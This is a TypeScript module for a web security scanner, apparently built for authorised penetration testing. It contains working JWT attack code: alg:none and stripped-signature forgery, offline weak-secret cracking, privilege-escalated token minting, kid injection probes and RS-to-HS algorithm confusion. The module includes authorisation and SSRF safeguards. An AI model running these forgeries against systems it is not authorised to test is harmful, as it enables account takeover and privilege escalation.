import { createHmac, createPublicKey } from 'crypto';
import {
  JWT_ALG_NONE_VARIANTS,
  JWT_KID_INJECTIONS,
  JWT_PRIVILEGE_CLAIMS,
  JWT_PRIVILEGE_VALUES,
  JWT_WEAK_SECRETS,
} from '../lib/payload-corpus.js';
import {
  type LogFn,
  type Target,
  type HttpResponse,
  request,
  calibrate,
  isSoft404,
  isAuthPage,
  isGenericErrorPage,
  similarity,
  sanitizePreview,
} from './shared.js';

interface JwtParts {
  raw: string;
  header: Record<string, any>;
  payload: Record<string, any>;
  signature: string;
  signingInput: string;
}

function decodeSegment(segment: string): any | null {
  try {
    const text = Buffer.from(segment.replace(/-/g, '+').replace(/_/g, '/'), 'base64').toString('utf8');
    const parsed = JSON.parse(text);
    return parsed && typeof parsed === 'object' ? parsed : null;
  } catch {
    return null;
  }
}

function parseJwt(raw: string): JwtParts | null {
  const token = String(raw || '').trim().replace(/^Bearer\s+/i, '');
  const parts = token.split('.');
  if (parts.length !== 3) return null;
  const header = decodeSegment(parts[0]);
  const payload = decodeSegment(parts[1]);
  if (!header || !payload) return null;
  return { raw: token, header, payload, signature: parts[2], signingInput: `${parts[0]}.${parts[1]}` };
}

function b64url(input: string | Buffer): string {
  return Buffer.from(input).toString('base64url');
}

function signHs256(signingInput: string, secret: string | Buffer): string {
  return createHmac('sha256', secret).update(signingInput).digest('base64url');
}

function buildToken(header: Record<string, any>, payload: Record<string, any>, signature = ''): string {
  return `${b64url(JSON.stringify(header))}.${b64url(JSON.stringify(payload))}.${signature}`;
}

/**
 * Target-derived secret guesses. Operators reuse the host name, product name
 * and simple suffixes far more often than any published list admits. These are
 * cheap to test locally and never leave the process.
 */
function weakSecretCandidates(target: Target): string[] {
  const label = target.host.split('.')[0] || target.host;
  const names = new Set<string>([
    ...JWT_WEAK_SECRETS,
    target.host,
    target.origin,
    label,
    `${label}secret`,
    `${label}-secret`,
    `${label}_secret`,
    `${label}123`,
    `${label}1234`,
    `${label}jwt`,
    `${label}JWT`,
  ]);
  return [...names].filter(secret => secret.length <= 80);
}

/**
 * Recompute the HMAC over the token's signing input with each guess. A match
 * proves the signing key, because the target already accepted this exact token
 * on a protected endpoint.
 */
function crackWeakSecret(jwt: JwtParts, secrets: string[]): string | null {
  if (!/^HS/i.test(String(jwt.header.alg || ''))) return null;
  for (const secret of secrets) {
    if (signHs256(jwt.signingInput, secret) === jwt.signature) return secret;
  }
  return null;
}

/**
 * Add claims that commonly drive authorization without removing anything the
 * application may still require (sub, iat, exp, iss, aud, jti).
 */
function elevatePayload(payload: Record<string, any>, value: string | number | boolean): Record<string, any> {
  const next: Record<string, any> = { ...payload };
  let changed = false;
  for (const claim of JWT_PRIVILEGE_CLAIMS) {
    if (claim in next) {
      next[claim] = claim === 'roles' || claim === 'scopes' || claim === 'permissions' || claim === 'groups'
        ? [value, 'admin'].filter((entry, index, all) => all.indexOf(entry) === index)
        : value;
      changed = true;
    }
  }
  if (!changed) {
    next.admin = value;
    next.role = value;
  }
  return next;
}

function discoverTokenIn(res: HttpResponse | null): string {
  if (!res) return '';
  const jwtRe = /eyJ[A-Za-z0-9_-]{5,}\.[A-Za-z0-9_-]{5,}\.[A-Za-z0-9_-]*/;
  const headerHit = jwtRe.exec(res.headers['authorization'] || '') || jwtRe.exec(res.headers['x-access-token'] || '');
  if (headerHit) return headerHit[0];
  const cookieHit = jwtRe.exec(res.setCookies.join('; '));
  if (cookieHit) return cookieHit[0];
  const bodyHit = jwtRe.exec(res.body.slice(0, 400_000));
  return bodyHit ? bodyHit[0] : '';
}

/** Was the forged token actually accepted, or did we just get the public page again? */
function accepted(
  res: HttpResponse | null,
  baseline: HttpResponse | null,
  cal: Awaited<ReturnType<typeof calibrate>>,
): boolean {
  if (!res) return false;
  if (![200, 201, 202, 204, 206].includes(res.status)) return false;
  if (isAuthPage(res.body, res.url)) return false;
  if (isGenericErrorPage(res.body)) return false;
  if (isSoft404(res, cal)) return false;
  if (baseline && [200, 201, 202, 204, 206].includes(baseline.status) && similarity(res, baseline) >= 0.97) {
    // The endpoint already serves this content to anonymous clients; the token
    // proved nothing.
    return false;
  }
  return true;
}

async function jwksCandidates(target: Target, jwt: JwtParts): Promise<string[]> {
  const urls = new Set<string>();
  if (typeof jwt.header.jku === 'string' && /^https?:\/\//i.test(jwt.header.jku)) {
    try {
      const jku = new URL(jwt.header.jku);
      // Never fetch a key URL chosen by the token holder from an unrelated
      // origin: that would turn the scanner into an SSRF proxy.
      if (jku.origin === target.origin) urls.add(jku.toString());
    } catch { /* invalid jku */ }
  }
  urls.add(`${target.origin}/.well-known/jwks.json`);
  urls.add(`${target.origin}/jwks.json`);

  const discovery = await request(`${target.origin}/.well-known/openid-configuration`, { timeoutMs: 4000 });
  if (discovery && discovery.status === 200 && !discovery.binary) {
    try {
      const config = JSON.parse(discovery.body);
      if (typeof config.jwks_uri === 'string' && /^https?:\/\//i.test(config.jwks_uri)) {
        const jwksUrl = new URL(config.jwks_uri);
        if (jwksUrl.origin === target.origin) urls.add(jwksUrl.toString());
      }
    } catch { /* not JSON */ }
  }
  return [...urls];
}

async function fetchPublicKeyPem(target: Target, jwt: JwtParts, log: LogFn): Promise<string | null> {
  if (typeof jwt.header.jku === 'string') {
    try {
      const jku = new URL(jwt.header.jku);
      if (jku.origin !== target.origin) {
        log(`[INFO] jku points off-origin (${jku.origin}); it was not fetched to avoid SSRF. Host the key on the target origin to test confusion.`);
      }
    } catch { /* invalid */ }
  }
  for (const url of await jwksCandidates(target, jwt)) {
    const res = await request(url, { timeoutMs: 5000 });
    if (!res || res.status !== 200 || res.binary) continue;
    try {
      const jwks = JSON.parse(res.body);
      const keys: any[] = Array.isArray(jwks?.keys) ? jwks.keys : [];
      const byKid = typeof jwt.header.kid === 'string'
        ? keys.find(k => k && String(k.kid) === String(jwt.header.kid))
        : null;
      const key = byKid || keys.find(k => k && k.kty && (k.use === undefined || k.use === 'sig'));
      if (!key) continue;
      const publicKey = createPublicKey({ key, format: 'jwk' } as any);
      const pem = publicKey.export({ type: 'spki', format: 'pem' }).toString();
      log(`[DEBUG] Retrieved public key from ${url.replace(target.origin, '')} (${key.kty}${key.kid ? `, kid=${key.kid}` : ''}).`);
      return pem;
    } catch {
      // Try the next candidate; malformed JWKS is common.
    }
  }
  return null;
}

export async function runJwtDetector(target: Target, log: LogFn, opt: Record<string, any>): Promise<void> {
  log(`[INFO] JWT & Token Engine — structural review plus authorization-boundary forgery tests`);
  const cal = await calibrate(target.origin, target.path, 5000);
  const baseline = cal.target || cal.root;
  if (!baseline) {
    log(`[ERROR] Target unreachable.`);
    return;
  }

  const supplied = String(opt.token || '').trim();
  const discovered = supplied ? '' : discoverTokenIn(baseline) || discoverTokenIn(cal.root);
  const tokenRaw = supplied || discovered;
  if (!tokenRaw) {
    log(`[INFO] No JWT was supplied and none was found in headers, cookies or page source.`);
    log(`[INFO] Provide a token in the UI to run claim analysis and signature tests.`);
    return;
  }
  if (discovered) log(`[INFO] Token discovered in the target response; structural analysis only until you confirm it is yours to test.`);

  const jwt = parseJwt(tokenRaw);
  if (!jwt) {
    log(`[ERROR] The supplied value is not a three-part JWT.`);
    return;
  }

  log(`[ACTIVE] Phase 1: header and claim analysis`);
  log(`[DEBUG] alg=${jwt.header.alg ?? '(none)'} typ=${jwt.header.typ || 'JWT'}${jwt.header.kid ? ` kid=${jwt.header.kid}` : ''}`);
  if (jwt.payload.iss) log(`[DEBUG] iss=${jwt.payload.iss}`);
  if (jwt.payload.sub) log(`[DEBUG] sub=${String(jwt.payload.sub).slice(0, 80)}`);
  if (typeof jwt.payload.exp === 'number') {
    const expires = new Date(jwt.payload.exp * 1000);
    log(`[DEBUG] exp=${expires.toISOString()} ${Date.now() > expires.getTime() ? '(expired)' : '(not expired)'}`);
  } else {
    log(`[INFO] The token has no exp claim, so it never expires on its own.`);
  }
  if (jwt.header.jku) log(`[WARN] The header contains jku=${jwt.header.jku}. This is only a weakness if the server fetches it without an allow-list; presence alone is not proof.`);
  if (jwt.header.jwk) log(`[WARN] The header embeds a jwk. Test whether the server trusts it; presence alone is not proof.`);
  if (jwt.header.x5u) log(`[WARN] The header contains x5u=${jwt.header.x5u}. Same trust question as jku: only a finding if an off-origin key is fetched and used.`);
  if (jwt.header.x5c) log(`[INFO] The header embeds an x5c certificate chain. A server that verifies against it without pinning the trust root is forgeable.`);
  if (jwt.header.kid) log(`[INFO] The header contains kid=${String(jwt.header.kid).slice(0, 60)}. Injection is only confirmed if a crafted kid changes signature verification.`);
  if (jwt.header.crit) log(`[INFO] The header contains crit=${JSON.stringify(jwt.header.crit)}. Unknown critical headers should be rejected; test them manually.`);

  if (discovered) {
    log(`[INFO] Structural analysis complete. Active forgery tests are skipped for a token discovered in the response; supply a token you are authorised to test to check signature acceptance.`);
    log(`[DONE] JWT structural analysis complete.`);
    return;
  }

  // An expired token that is still accepted is a real finding, but only when
  // the endpoint is protected.
  const attack = String(opt.attack || 'all');
  const canTestNone = attack === 'all' || attack === 'none';
  const canTestConfusion = attack === 'all' || attack === 'confusion';

  const authenticated = await request(target.url.toString(), {
    timeoutMs: 6000,
    headers: { Authorization: `Bearer ${jwt.raw}` },
  });
  const protectedEndpoint =
    !!authenticated &&
    accepted(authenticated, baseline, cal) &&
    (!baseline || baseline.status === 401 || baseline.status === 403 || similarity(authenticated, baseline) < 0.9);

  if (!protectedEndpoint) {
    log(`[INFO] ${target.path} does not return protected content for this token, so signature-forgery acceptance cannot be proven here.`);
    log(`[INFO] Point the scan at an authenticated API endpoint (for example /api/me) to run the active tests.`);
    log(`[DONE] JWT structural analysis complete; active forgery tests skipped.`);
    return;
  }
  log(`[INFO] Authorization boundary confirmed: the valid token returns protected content that anonymous requests do not.`);

  const expired = typeof jwt.payload.exp === 'number' && jwt.payload.exp * 1000 < Date.now();
  if (expired) {
    const res = await request(target.url.toString(), { timeoutMs: 6000, headers: { Authorization: `Bearer ${jwt.raw}` } });
    if (accepted(res, baseline, cal)) {
      log(`[HIGH] The target accepted an already-expired token (exp ${new Date(jwt.payload.exp * 1000).toISOString()}) on ${target.path}. Expiry is not enforced.`);
    } else {
      log(`[INFO] The expired token was rejected. Expiry appears enforced.`);
    }
  }

  let confirmed = 0;

  if (canTestNone) {
    log(`[ACTIVE] Phase 2: unsigned token (alg:none casings) and stripped-signature tests`);
    let noneAccepted = '';
    for (const alg of JWT_ALG_NONE_VARIANTS) {
      const noneToken = buildToken({ ...jwt.header, alg }, jwt.payload, '');
      const noneRes = await request(target.url.toString(), { timeoutMs: 6000, headers: { Authorization: `Bearer ${noneToken}` } });
      if (accepted(noneRes, baseline, cal)) {
        noneAccepted = alg;
        confirmed++;
        log(`[CRITICAL] The server accepted an unsigned alg:${alg} token on ${target.path}. Anyone can forge an identity.`);
        break;
      }
      log(`[DEBUG] alg:${alg} was rejected (HTTP ${noneRes?.status ?? 'n/a'}).`);
    }
    if (!noneAccepted) log(`[DEBUG] All alg:none casing variants were rejected.`);

    const stripped = `${jwt.signingInput}.`;
    const stripRes = await request(target.url.toString(), { timeoutMs: 6000, headers: { Authorization: `Bearer ${stripped}` } });
    if (accepted(stripRes, baseline, cal)) {
      confirmed++;
      log(`[CRITICAL] The server accepted a token with an empty signature on ${target.path}. Signature verification is missing.`);
    } else {
      log(`[DEBUG] Empty signature was rejected (HTTP ${stripRes?.status ?? 'n/a'}).`);
    }

    // ── Offline weak-secret recovery ──
    // The target has already accepted this exact token, so a matching HMAC is
    // proof of the signing key, not a guess. Once the key is known, forging a
    // token with elevated claims is deterministic.
    if (/^HS/i.test(String(jwt.header.alg || ''))) {
      log(`[ACTIVE] Phase 2b: offline weak-secret recovery against the built-in corpus`);
      const recovered = crackWeakSecret(jwt, weakSecretCandidates(target));
      if (!recovered) {
        log(`[INFO] The token signature did not match the built-in or target-derived weak-secret corpus. Use hashcat mode 16500 with a site-specific wordlist for a deeper crack.`);
      } else {
        confirmed++;
        const shown = recovered === '' ? '(empty string)' : JSON.stringify(recovered);
        log(`[CRITICAL] JWT signing secret recovered offline: ${shown}. The target already accepted a token signed with this key, so an attacker can mint arbitrary tokens.`);

        let elevatedAccepted = false;
        let elevatedValue: string | number | boolean = 'admin';
        let elevatedRes: HttpResponse | null = null;
        for (const value of JWT_PRIVILEGE_VALUES) {
          const forgedPayload = elevatePayload(jwt.payload, value);
          const forgedInput = `${b64url(JSON.stringify(jwt.header))}.${b64url(JSON.stringify(forgedPayload))}`;
          const forgedToken = `${forgedInput}.${signHs256(forgedInput, recovered)}`;
          const forgedRes = await request(target.url.toString(), { timeoutMs: 6000, headers: { Authorization: `Bearer ${forgedToken}` } });
          if (accepted(forgedRes, baseline, cal)) {
            elevatedAccepted = true;
            elevatedValue = value;
            elevatedRes = forgedRes;
            break;
          }
        }
        if (elevatedAccepted && elevatedRes) {
          const sameContent = !!authenticated && similarity(elevatedRes, authenticated) >= 0.97;
          if (sameContent) {
            // The secret recovery above is already the confirmed finding. A
            // re-signed token with the same effective claims proving nothing
            // extra must not be counted a second time or escalated further.
            log(`[INFO] A re-signed token with claim value ${JSON.stringify(elevatedValue)} was accepted, but the response is identical to the original token. This endpoint does not branch on that claim, so it does not add a privilege-escalation finding.`);
          } else {
            confirmed++;
            log(`[CRITICAL] A re-signed token with elevated claim value ${JSON.stringify(elevatedValue)} returned different protected content on ${target.path}. Because the signing secret is known, an attacker can mint that identity.`);
          }
        } else {
          log(`[INFO] The recovered secret already proves signature forgery, but no elevated claim value changed the response on this endpoint. Test the claims against the authorization endpoint that issues the token.`);
        }
      }
    }

    // ── kid injection ──
    // Path-based kid probes are signed with the known content of the referenced
    // file, so acceptance proves the server used that file as the HMAC key.
    // SQL/command probes are only reported when their output or error appears.
    if (/^HS/i.test(String(jwt.header.alg || ''))) {
      log(`[ACTIVE] Phase 2c: kid header injection (file path, SQL, command)`);
      for (const probe of JWT_KID_INJECTIONS) {
        let hit = false;
        if (probe.secrets && probe.secrets.length) {
          for (const secret of probe.secrets) {
            const header = { ...jwt.header, kid: probe.kid };
            const input = `${b64url(JSON.stringify(header))}.${b64url(JSON.stringify(jwt.payload))}`;
            const token = `${input}.${signHs256(input, secret)}`;
            const res = await request(target.url.toString(), { timeoutMs: 6000, headers: { Authorization: `Bearer ${token}` } });
            if (accepted(res, baseline, cal)) {
              confirmed++;
              hit = true;
              log(`[${probe.severity.toUpperCase()}] kid injection confirmed: ${probe.name}. The server used the file content ${JSON.stringify(secret)} as the HMAC key and accepted the forged token on ${target.path}.`);
              break;
            }
          }
        }
        if (!hit && probe.evidence) {
          const header = { ...jwt.header, kid: probe.kid };
          const token = buildToken(header, jwt.payload, jwt.signature);
          const res = await request(target.url.toString(), { timeoutMs: 6000, headers: { Authorization: `Bearer ${token}` } });
          if (res && probe.evidence.test(res.text || '')) {
            confirmed++;
            log(`[${probe.severity.toUpperCase()}] kid injection disclosed output/error: ${probe.name}. The kid value reached an unsafe sink before token verification.`);
          }
        }
      }
    }
  }

  if (canTestConfusion && /^RS|^PS|^ES/i.test(String(jwt.header.alg || ''))) {
    log(`[ACTIVE] Phase 3: algorithm confusion (${jwt.header.alg} → HS256 signed with the public key)`);
    const pem = await fetchPublicKeyPem(target, jwt, log);
    if (!pem) {
      log(`[INFO] No public key was retrievable from jku/JWKS, so the confusion test cannot be run honestly.`);
    } else {
      // This is the real attack: HMAC-SHA256 with the PEM public key as the
      // secret. A placeholder signature would always fail and prove nothing.
      const confusionHeader = { ...jwt.header, alg: 'HS256' };
      const confusionInput = `${b64url(JSON.stringify(confusionHeader))}.${b64url(JSON.stringify(jwt.payload))}`;
      const confusionToken = `${confusionInput}.${signHs256(confusionInput, pem)}`;
      const res = await request(target.url.toString(), { timeoutMs: 6000, headers: { Authorization: `Bearer ${confusionToken}` } });
      if (accepted(res, baseline, cal)) {
        confirmed++;
        log(`[CRITICAL] Algorithm confusion confirmed: the server verified an HS256 token signed with its own public key on ${target.path}.`);
      } else {
        log(`[DEBUG] Algorithm confusion was rejected (HTTP ${res?.status ?? 'n/a'}).`);
      }
    }
  } else if (canTestConfusion) {
    log(`[INFO] Token algorithm is ${jwt.header.alg || '(none)'}; RS/PS/ES→HS confusion does not apply.`);
  }

  if (/^HS/i.test(String(jwt.header.alg || ''))) {
    log(`[INFO] The built-in weak-secret corpus is a high-signal subset, not a full crack. For deeper coverage use hashcat -m 16500 with a site-specific wordlist against a token you are authorised to test.`);
  }

  log(`[DONE] JWT engine complete: ${confirmed} confirmed signature bypass(es).`);
  if (confirmed === 0) log(`[INFO] No signature bypass was confirmed. Header features such as kid/jku are reported for review, not as findings.`);
}
